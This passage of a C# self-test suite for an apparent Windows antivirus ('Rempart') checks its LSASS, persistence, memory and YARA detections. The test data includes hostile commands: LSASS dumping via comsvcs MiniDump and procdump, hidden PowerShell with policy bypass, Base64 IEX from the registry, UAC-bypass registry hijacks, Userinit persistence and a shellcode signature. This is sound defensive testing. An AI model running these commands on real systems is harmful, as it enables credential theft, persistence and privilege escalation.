            Check(name, v, score, expectation, expected);
        }

        Lsass("LSASS : Windows Installer pendant une installation", @"C:\Windows\System32\msiexec.exe", @"C:\Windows\System32\msiexec.exe /V",
            TrustLevel.Microsoft, 0x1410, Clean, "Clean (faux positif corrigé)");
        Lsass("LSASS : node.exe qui liste les processus", @"C:\Program Files\nodejs\node.exe", "node.exe server.js",
            TrustLevel.Signed, 0x410, Clean, "Clean");
        Lsass("LSASS : rundll32 + comsvcs MiniDump", @"C:\Windows\System32\rundll32.exe",
            S(@"rundll32.exe C:\Windows\System32\comsvcs", ".dll, Mini", @"Dump 624 C:\Temp\x.bin full"), TrustLevel.Microsoft, 0x1FFFFF, Malicious, "Malicious");
        Lsass("LSASS : procdump (vidage complet de LSASS)", @"C:\Tools\procdump64.exe", S("procdump64.exe -accepteula -ma", " lsass.exe out.dmp"),
            TrustLevel.Signed, 0x1410, Malicious, "Malicious");
        Lsass("LSASS : outil de vidage signé Microsoft (createdump)", @"C:\Program Files\dotnet\shared\Microsoft.NETCore.App\10.0.0\createdump.exe",
            "createdump.exe -f out.dmp 624", TrustLevel.Microsoft, 0x1410, Malicious, "Malicious");
        Lsass("LSASS : « Get-Process lsass » dans PowerShell", @"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            "powershell -c Get-Process lsass", TrustLevel.Microsoft, 0x1410, v => v == Verdict.Suspicious, "Suspicious (pause + décision)");
        Lsass("LSASS : programme non signé lancé depuis Temp", @"C:\Users\Bob\AppData\Local\Temp\outil.exe", "outil.exe",
            TrustLevel.Unsigned, 0x1010, Malicious, "Malicious");

        // Fichiers « lsass » : Windows Update n'est pas un voleur de mots de passe.
        Truth("LSASS : Windows Update met à jour le composant lsass.exe", !Rempart.Service.Shields.SpywareShield.IsLsassDumpCandidate(
            @"C:\Windows\WinSxS\Temp\PendingRenames\939e3634.amd64_microsoft-windows-lsa-minwin_10.0.19041.6328_lsass.exe_682060de",
            windowsComponent: true, afterLsassAccess: false), "ignoré (faux positif corrigé)");
        Truth("LSASS : Gestionnaire des tâches qui vide LSASS (lsass.DMP)", Rempart.Service.Shields.SpywareShield.IsLsassDumpCandidate(
            @"C:\Users\Bob\AppData\Local\Temp\lsass.DMP", windowsComponent: true, afterLsassAccess: true), "vidage détecté");
        Truth("LSASS : outil non signé qui écrit un vidage après lecture de LSASS", Rempart.Service.Shields.SpywareShield.IsLsassDumpCandidate(
            @"C:\Temp\rapport.dmp", windowsComponent: false, afterLsassAccess: true), "vidage détecté");

        // Fin de création d'un processus : un programme déjà lancé n'est pas « en cours de création », l'attente ne bloque pas.
        var creationWatch = System.Diagnostics.Stopwatch.StartNew();
        Rempart.Service.Native.ProcessNative.WaitUntilCreated(Environment.ProcessId, 2000);
        Truth("Création de processus : programme déjà lancé reconnu, sans attente",
            !Rempart.Service.Native.ProcessNative.IsBeingCreated(Environment.ProcessId) && creationWatch.ElapsedMilliseconds < 500 &&
            !Rempart.Service.Native.ProcessNative.IsBeingCreated(0x7FFFFFF0), "aucune attente");

        // Programme .NET « fichier unique » (moteur .NET intégré au .exe) : son code compilé à la volée n'est pas du code caché.
        string hostPacks = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ProgramFiles), @"dotnet\packs\Microsoft.NETCore.App.Host.win-x64");
        string? singleFileHost = Directory.Exists(hostPacks)
            ? Directory.GetFiles(hostPacks, "singlefilehost.exe", SearchOption.AllDirectories).OrderBy(p => p, StringComparer.OrdinalIgnoreCase).LastOrDefault()
            : null;
        string[] runtimeExports = { "DotNetRuntimeInfo", "CLRJitAttachState", "g_dacTable", "MetaDataGetDispenser" };
        if (singleFileHost is not null)
        {
            Truth("Programme .NET « fichier unique » reconnu (compilation à la volée)",
                Rempart.Service.Native.PeExports.CountMatches(singleFileHost, runtimeExports) >= 2, "moteur .NET intégré reconnu (faux positif corrigé)");
        }

        Truth("Bloc-notes : aucun moteur .NET intégré", Rempart.Service.Native.PeExports.CountMatches(
            Path.Combine(Environment.SystemDirectory, "notepad.exe"), runtimeExports) == 0, "non reconnu comme .NET");

        // Démarrage automatique (bouclier « Démarrage automatique ») : quoi, d'où, signé ou non, et quel emplacement.
        Console.WriteLine();
        void Persist(string name, Rempart.Service.Shields.PersistenceChange change, Func<Verdict, bool> expectation, string expected)
        {
            var v = Rempart.Service.Shields.PersistenceAnalyzer.Evaluate(change, engine, options);
            var verdict = v.Score >= options.MaliciousThreshold ? Verdict.Malicious : v.Score >= options.SuspiciousThreshold ? Verdict.Suspicious : Verdict.Clean;
            Check(name, verdict, v.Score, expectation, expected);
            if (!expectation(verdict))
            {
                Console.WriteLine($"             · {v.Reason}");
            }
        }

        const string Userinit = @"C:\Windows\system32\userinit.exe,";
        const string RunKey = @"HKU\S-1-5-21-1\Software\Microsoft\Windows\CurrentVersion\Run";
        Persist("Démarrage : Bloc-notes inscrit dans la clé Run",
            new(Rempart.Service.Shields.PersistenceKind.CommandList, "Clé Run (utilisateur)", RunKey, "Notes",
                Path.Combine(Environment.SystemDirectory, "notepad.exe"), null, null, 0), Clean, "Clean");
        Persist("Démarrage : PowerShell caché lançant un script de Temp",
            new(Rempart.Service.Shields.PersistenceKind.CommandList, "Clé Run (utilisateur)", RunKey, "MiseAJour",
                S("powershell.exe -Window", "Style Hidden -Execution", @"Policy Bypass -File C:\Users\Bob\AppData\Local\Temp\maj.ps1"), null, null, 0),
            AtLeastSuspicious, "Suspicious ou Malicious");
        Persist("Démarrage : programme ajouté à Winlogon Userinit",
            new(Rempart.Service.Shields.PersistenceKind.SensitiveValue, "Winlogon Userinit", @"HKLM\...\Winlogon", "Userinit",
                Userinit + @"C:\Users\Public\svc.exe", Userinit, Userinit, 90), Malicious, "Malicious");
        Persist("Démarrage : Winlogon Userinit par défaut",
            new(Rempart.Service.Shields.PersistenceKind.SensitiveValue, "Winlogon Userinit", @"HKLM\...\Winlogon", "Userinit",
                Userinit, null, Userinit, 90), Clean, "Clean");
        Persist("Démarrage : BootExecute modifié",
            new(Rempart.Service.Shields.PersistenceKind.SensitiveValue, "BootExecute", @"HKLM\...\Session Manager", "BootExecute",
                "autocheck autoche *", "autocheck autochk *", "autocheck autochk *", 90), Malicious, "Malicious");
        Persist("Démarrage : dossier Démarrage redirigé vers Temp",
            new(Rempart.Service.Shields.PersistenceKind.SensitiveValue, "Emplacement du dossier Démarrage", @"HKU\...\User Shell Folders", "Startup",
                @"C:\Users\Bob\AppData\Local\Temp\demarrage", null, @"%USERPROFILE%\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup", 85),
            Malicious, "Malicious");
        Persist("Démarrage : PowerShell caché + contournement (type SystemBC)",
            new(Rempart.Service.Shields.PersistenceKind.CommandList, "Clé Run (utilisateur)", RunKey, "socks5",
                S("powershell.exe -window", "style hidden -Execution", "Policy By", "pass -File"), null, null, 0),
            AtLeastSuspicious, "Suspicious ou Malicious");
        Persist("Démarrage : rundll32 chargeant une DLL hors de Windows (type Turla)",
            new(Rempart.Service.Shields.PersistenceKind.CommandList, "Clé Run (utilisateur)", RunKey, "maj_auto",
                S("rundll32.exe \"C:\\Outils\\charge", ".dll\", StartRoutine"), null, null, 0),
            AtLeastSuspicious, "Suspicious ou Malicious");
        Persist("Démarrage : action « ouvrir » de la corbeille détournée",
            new(Rempart.Service.Shields.PersistenceKind.ShellCommand, "Commande de la corbeille",
                @"HKU\...\CLSID\{645FF040-5081-101B-9F08-00AA002F954E}\shell\open\command", "", "calc.exe", null, null, 85),
            Malicious, "Malicious");
        Persist("Tâche planifiée : programme signé lancé à l'ouverture de session",
            new(Rempart.Service.Shields.PersistenceKind.ScheduledTask, "Tâche planifiée (au démarrage / à l'ouverture de session)",
                @"\MiseAJourEditeur", @"\MiseAJourEditeur", Path.Combine(Environment.SystemDirectory, "notepad.exe"), null, null, 15), Clean, "Clean");
        Persist("Tâche planifiée masquée (SYSTEM) lançant PowerShell depuis Temp",
            new(Rempart.Service.Shields.PersistenceKind.ScheduledTask, "Tâche planifiée (masquée, compte SYSTEM)", @"\Updater", @"\Updater",
                S("powershell.exe -Window", "Style Hidden -File C:\\Users\\Bob\\AppData\\Local\\Temp\\u.ps1"), null, null, 60),
            Malicious, "Malicious");
        Persist("Tâche planifiée : PowerShell exécutant du code Base64 lu dans le registre",
            new(Rempart.Service.Shields.PersistenceKind.ScheduledTask, "Tâche planifiée (répétée)", @"\ATOMIC", @"\ATOMIC",
                S("cmd /c start /min \"\" powershell.exe -Command I", "EX([System.Text.Encoding]::ASCII.GetString([System.Convert]::From",
                    "Base64String((Get-ItemProperty -Path HKCU:\\SOFTWARE\\Test).test)))"), null, null, 15),
            AtLeastSuspicious, "Suspicious ou Malicious");
        Persist("Démarrage : script .vbs déposé dans le dossier Démarrage",
            new(Rempart.Service.Shields.PersistenceKind.StartupFile, "Fichier du dossier Démarrage",
                @"C:\Users\Bob\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup", "maj.vbs",
                @"C:\Users\Bob\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\maj.vbs", null, null, 10),
            v => v == Verdict.Suspicious, "Suspicious (alerte)");
        Persist("Démarrage : ouverture des consoles .msc détournée (contournement UAC)",
            new(Rempart.Service.Shields.PersistenceKind.ShellCommand, "Ouverture des consoles .msc détournée (contournement UAC)",
                @"HKU\S-1-5-21-1_Classes\mscfile\shell\open\command", "", Path.Combine(Environment.SystemDirectory, "calc.exe"), null, null, 90),
            Malicious, "Malicious");
        Persist("Démarrage : commande d'élévation .exe détournée (sdclt IsolatedCommand)",
            new(Rempart.Service.Shields.PersistenceKind.SensitiveValue, "Commande d'élévation détournée (contournement UAC via sdclt)",
                @"HKU\S-1-5-21-1_Classes\exefile\shell\runas\command", "IsolatedCommand", "cmd.exe /c calc.exe", null, "", 90),
            Malicious, "Malicious");
        Persist("Démarrage : ouverture des .exe (machine) à sa valeur Windows",
            new(Rempart.Service.Shields.PersistenceKind.SensitiveValue, "Ouverture des programmes .exe (machine)",
                @"HKLM\Software\Classes\exefile\shell\open\command", "", "\"%1\" %*", null, "\"%1\" %*", 90), Clean, "Clean");
        Persist("Tâche planifiée : programme absent dans VirtualStore (chemin entre %)",
            new(Rempart.Service.Shields.PersistenceKind.ScheduledTask, "Tâche planifiée (répétée)", @"\CertCheck", @"\CertCheck",
                @"%C:\Users\Bob\AppData\Local%\VirtualStore\certcheck.exe", null, null, 15),
            v => v == Verdict.Suspicious, "Suspicious (alerte)");
        Persist("Tâche planifiée masquée : programme Windows suivi d'un guillemet isolé",
            new(Rempart.Service.Shields.PersistenceKind.ScheduledTask, "Tâche planifiée (masquée)", @"\Cachee", @"\Cachee",
                Path.Combine(Environment.SystemDirectory, "calc.exe") + "\"", null, null, 55),
            Clean, "Clean (programme Windows signé, cible bien lue)");
        Persist("Tâche masquée SYSTEM de Windows Update (programme signé installé)",
            new(Rempart.Service.Shields.PersistenceKind.ScheduledTask, "Tâche planifiée (masquée, au démarrage, compte SYSTEM)",
                @"\Microsoft\Windows\WindowsUpdate\RUXIM\PLUGScheduler", @"\Microsoft\Windows\WindowsUpdate\RUXIM\PLUGScheduler",
                "\"" + Path.Combine(Environment.SystemDirectory, "notepad.exe") + "\"", null, null, 60),
            Clean, "Clean (faux positif corrigé)");
        Persist("Tâche masquée SYSTEM lançant un programme non signé de Temp",
            new(Rempart.Service.Shields.PersistenceKind.ScheduledTask, "Tâche planifiée (masquée, compte SYSTEM)", @"\Maj", @"\Maj",
                @"C:\Users\Bob\AppData\Local\Temp\maj.exe", null, null, 60),
            AtLeastSuspicious, "Suspicious ou Malicious");

        // Discernement : la certitude naît de la concordance d'indices indépendants, jamais d'un indice faible isolé.
        Console.WriteLine();
        void Judge(string name, int[] weights, double factor, Func<Verdict, bool> expectation, string expected)
        {
            int s = Rempart.Service.Behavior.BehaviorJudge.Combine(weights, factor);
            var verdict = s >= options.MaliciousThreshold ? Verdict.Malicious : s >= options.SuspiciousThreshold ? Verdict.Suspicious : Verdict.Clean;
            Check(name, verdict, s, expectation, expected);
        }

        Judge("Discernement : code sans fichier en mémoire, seul", new[] { 35 }, 1.0, Clean, "Clean (indice isolé : aucune action)");
        Judge("Discernement : code sans fichier + lance cmd.exe (jeu + overlay)", new[] { 35, 15 }, 1.0, Clean, "Clean");
        Judge("Discernement : droits d'écriture sur un autre programme, seuls", new[] { 25 }, 1.0, Clean, "Clean");
        Judge("Discernement : thread créé dans un autre programme", new[] { 70 }, 1.0, v => v == Verdict.Suspicious, "Suspicious (pause + décision)");
        Judge("Discernement : idem par un logiciel installé (Program Files)", new[] { 70 }, 0.8, v => v == Verdict.Suspicious, "Suspicious");
        Judge("Discernement : code injecté hors de tout fichier", new[] { 95 }, 1.0, Malicious, "Malicious");
        Judge("Discernement : thread caché dans son processus + code modifiable", new[] { 70, 35 }, 1.0, Malicious, "Malicious");
        Judge("Discernement : accès + thread distant + conséquence", new[] { 25, 70, 30 }, 1.0, Malicious, "Malicious");

        void Truth(string name, bool ok, string expected)
        {
            if (!ok)
            {
                failures++;
            }

            Console.ForegroundColor = ok ? ConsoleColor.Green : ConsoleColor.Red;
            Console.Write(ok ? "  RÉUSSI " : "  ÉCHEC  ");
            Console.ResetColor();
            Console.WriteLine($"{name,-58} → {(ok ? "vérifié" : "NON vérifié")}, attendu : {expected}");
        }

        // Inspection mémoire en lecture seule, sur le processus de test lui-même (aucun code n'est exécuté).
        int me = Environment.ProcessId;
        ulong sleepAddress = (ulong)(long)NativeLibrary.GetExport(NativeLibrary.Load("kernel32.dll"), "Sleep");
        var known = Native.MemoryInspector.InspectAddress(me, sleepAddress);
        Truth("Mémoire : fonction de Windows rattachée à son fichier", known.Verified && known.Backing == Native.MemoryInspector.Backing.Image &&
            !known.OutsideAnyFile, "image disque (kernel32.dll)");
        IntPtr zone = VirtualAlloc(IntPtr.Zero, (UIntPtr)4096, 0x3000, 0x40);
        try
        {
            var hidden = Native.MemoryInspector.InspectAddress(me, (ulong)(long)zone);
            Truth("Mémoire : zone de code sans fichier reconnue", hidden.OutsideAnyFile && hidden.WritableCode, "hors de tout fichier");
            var inventory = Native.MemoryInspector.Scan(me);
            Truth("Mémoire : inventaire (zone retrouvée, moteur .NET reconnu)",
                inventory is not null && inventory.HasJitRuntime && inventory.CodeOutsideFiles.Any(r => r.Base == (ulong)(long)zone), "zone + JIT");
        }
        finally
        {
            VirtualFree(zone, UIntPtr.Zero, 0x8000);
        }

        // Signatures de charges d'attaque (octets fabriqués en mémoire pour le test, jamais exécutés ni écrits sur disque).
        byte[] FromHex(string hex) => Behavior.ShellcodeSignatures.Hex(hex).Select(b => b ?? 0).ToArray();
        var payloadStart = FromHex(S("FC 48 83 E4 ", "F0 E8 C0 00 00 00 41 51 41 50 52 51 56 48 31 D2 65 48 8B 52 60 48 8B 52 18"));
        Truth("Mémoire : début de charge d'attaque connue reconnu", Behavior.ShellcodeSignatures.Find(payloadStart) is not null, "reconnu");
        var ordinary = new byte[65536];
        new Random(7).NextBytes(ordinary);
        Truth("Mémoire : octets ordinaires non reconnus", Behavior.ShellcodeSignatures.Find(ordinary) is null, "aucune correspondance");

        // Pile d'appels : une fausse « adresse de retour » vers une zone sans fichier est posée dans la pile d'un thread
        // de test qui attend ; Rempart doit la retrouver. Aucun code n'est exécuté dans la zone (simples octets).
        Truth("Pile d'appels : appel reconnu avant une adresse de retour",
            Native.MemoryInspector.FollowsCallInstruction(new byte[] { 0, 0, 0, 0, 0, 0, 0xFF, 0xD5 }), "appel reconnu");
        Truth("Pile d'appels : simple donnée non prise pour un appel",
            !Native.MemoryInspector.FollowsCallInstruction(new byte[] { 1, 2, 3, 4, 5, 6, 7, 8 }), "ignorée");
        IntPtr fake = VirtualAlloc(IntPtr.Zero, (UIntPtr)4096, 0x3000, 0x40);
        try
        {
            Marshal.WriteByte(fake, 0x100, 0xFF);
            Marshal.WriteByte(fake, 0x101, 0xD5);
            ulong fakeReturn = (ulong)(long)fake + 0x102;
            using var ready = new ManualResetEvent(false);
            using var release = new ManualResetEvent(false);
            int waitingTid = 0;
            ulong keep = 0;
            var waiter = new Thread(() =>
            {
                waitingTid = (int)GetCurrentThreadId();
                Span<ulong> frame = stackalloc ulong[8];
                frame.Fill(fakeReturn);
                ready.Set();
                release.WaitOne();
                keep = frame[3];
            });
            waiter.Start();
            ready.WaitOne();
            Thread.Sleep(150);
            var fakeRegion = new Native.MemoryInspector.Region((ulong)(long)fake, 4096, 0x40, 0x20000, (ulong)(long)fake);
            ulong? found = Native.MemoryInspector.FindHiddenReturnAddress(me, waitingTid, new[] { fakeRegion }, 3000);
            release.Set();
            waiter.Join();
            Truth("Pile d'appels : origine cachée retrouvée dans la pile", found == fakeReturn && keep == fakeReturn, "adresse retrouvée");
        }
        finally
        {
            VirtualFree(fake, UIntPtr.Zero, 0x8000);
        }

        Console.WriteLine();
        string notepad = Path.Combine(Environment.SystemDirectory, "notepad.exe");
        if (!File.Exists(notepad))
        {
            notepad = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.Windows), "notepad.exe");
        }

        foreach (string sys in new[] { notepad, Path.Combine(Environment.SystemDirectory, "cmd.exe"), Path.Combine(Environment.SystemDirectory, "kernel32.dll") })
        {
            if (!File.Exists(sys))
            {
                continue;
            }

            var r = engine.ScanFile(sys, options);
            Check($"Binaire Windows : {Path.GetFileName(sys)} ({r.Trust})", r.Verdict, r.Score,
                v => v == Verdict.Clean && r.Trust == TrustLevel.Microsoft, "Clean + signé Microsoft");
        }

        // Sentinelles : instincts, mémoire, puis une vraie colonie dans un dossier temporaire.
        Console.WriteLine();
        SentinelTools.SelfTest(engine, Truth);

        // Outils détournés, transferts ordinaires, usages normaux, forteresse.
        Console.WriteLine();
        ToolTests.Run(engine, options, Truth);
        MonitorTests.Run(Truth);
        HardeningTests.Run(engine, options, Truth);
        FirewallTests.Run(Truth);
        FirewallTests.RunGuards(Truth);
        LaunchTests.RunOffline(Truth);

        // Mémoire immunitaire, agents (icônes, noms) et méga désinstalleur (Cerbère, Faucheuse, Coffre).
        Console.WriteLine();
        CleanerImmuneTests.Run(engine, options, Truth);

        // Moteur YARA : règles de test inoffensives compilées en mémoire (indépendantes des signatures téléchargées).
        Console.WriteLine();
        YaraSelfTest(Check);

        // Les binaires de Rempart ne doivent jamais ressembler à une menace (ni pour Rempart, ni pour un autre antivirus).
        Console.WriteLine();
        foreach (string own in new[] { "Rempart.Core.dll", "Rempart.Service.dll", "Rempart.dll", "Rempart.LabSim.dll" })
        {
            string path = Path.Combine(AppContext.BaseDirectory, own);
            if (!File.Exists(path))
            {
                continue;
            }

            var r = engine.ScanBuffer(File.ReadAllBytes(path), own, options);
            Check($"Binaire Rempart non détecté : {own}", r.Verdict, r.Score, Clean,
                "Clean" + (r.Verdict == Verdict.Clean ? "" : $" — détecté par {string.Join(", ", r.Findings.Select(f => f.RuleId))}"));
        }

        Console.WriteLine();
        Console.ForegroundColor = failures == 0 ? ConsoleColor.Green : ConsoleColor.Red;
        Console.WriteLine(failures == 0 ? "Tous les tests sont réussis." : $"{failures} test(s) en échec.");
        Console.ResetColor();
        return failures == 0 ? 0 : 1;
    }

    /// <summary>Vérifie l'interpréteur YARA (chaînes texte/hex, modificateurs, conditions) sur des règles et données inventées.</summary>
    private static void YaraSelfTest(Action<string, Verdict, int, Func<Verdict, bool>, string> check)
    {
        const string source = """
            rule Rempart_Test_Combo
            {
                meta:
                    description = "Test interne"
                    score = 80
                strings:
                    $a = "rempart-yara-alpha" ascii wide nocase
                    $b = { 52 45 4D ?? 41 [2-4] 54 ( 31 | 32 ) }
                condition:
                    uint16(0) == 0x5A4D and all of them and filesize < 10KB
            }

            private rule Rempart_Test_Base
            {
                strings:
                    $x = "zeta-marker"
                condition:
                    $x
            }

            rule Rempart_Test_Reference
            {
                strings:
                    $c = "omega" fullword
                condition:
                    Rempart_Test_Base and #c >= 3 and @c[1] < 100 and not $c at 0
            }

            rule Rempart_Test_Regex_Ignored
            {
                strings:
                    $r = /abc[0-9]+/
                condition:
                    $r
            }
            """;

        var yara = YaraEngine.Load(new[] { ("test.yar", source) });
        check("YARA : compilation (3 règles, 1 ignorée car non prise en charge)", yara.RuleCount == 2 && yara.SkippedCount == 1 ? Verdict.Clean : Verdict.Suspicious,
            yara.RuleCount, v => v == Verdict.Clean, "Clean");

        bool Matches(byte[] data, string rule) =>
            yara.Scan(data, data.Length, data.Length, null, FileKind.PE).Any(f => f.RuleId == "YARA." + rule);

        byte[] Build(bool mz, string body)
        {
            var bytes = new List<byte>();
            if (mz)
            {
                bytes.AddRange("MZ"u8.ToArray());
            }

            bytes.AddRange(Encoding.ASCII.GetBytes(body));
            bytes.AddRange(Encoding.Unicode.GetBytes("REMPART-YARA-ALPHA"));
            return bytes.ToArray();
        }

        byte[] positive = Build(true, "....REMxAyyyT2....");
        byte[] noMz = Build(false, "....REMxAyyyT2....");
        byte[] badHex = Build(true, "....REMxAyT2....");
        check("YARA : chaîne wide/nocase + hex à sauts/alternatives + uint16", Matches(positive, "Rempart_Test_Combo") ? Verdict.Malicious : Verdict.Clean, 80,
            v => v == Verdict.Malicious, "Malicious");
        check("YARA : en-tête MZ absent → règle non déclenchée", Matches(noMz, "Rempart_Test_Combo") ? Verdict.Malicious : Verdict.Clean, 0,
            v => v == Verdict.Clean, "Clean");
        check("YARA : saut hexadécimal trop court → règle non déclenchée", Matches(badHex, "Rempart_Test_Combo") ? Verdict.Malicious : Verdict.Clean, 0,
            v => v == Verdict.Clean, "Clean");

        byte[] reference = Encoding.ASCII.GetBytes("xx omega, omega; omega omegas zeta-marker");
        byte[] fewWords = Encoding.ASCII.GetBytes("xx omega, omegas omegaz zeta-marker omega1");
        check("YARA : référence de règle + #compte + @position + fullword", Matches(reference, "Rempart_Test_Reference") ? Verdict.Malicious : Verdict.Clean, 75,
            v => v == Verdict.Malicious, "Malicious");
        check("YARA : mots entiers insuffisants → règle non déclenchée", Matches(fewWords, "Rempart_Test_Reference") ? Verdict.Malicious : Verdict.Clean, 0,
            v => v == Verdict.Clean, "Clean");
    }
}
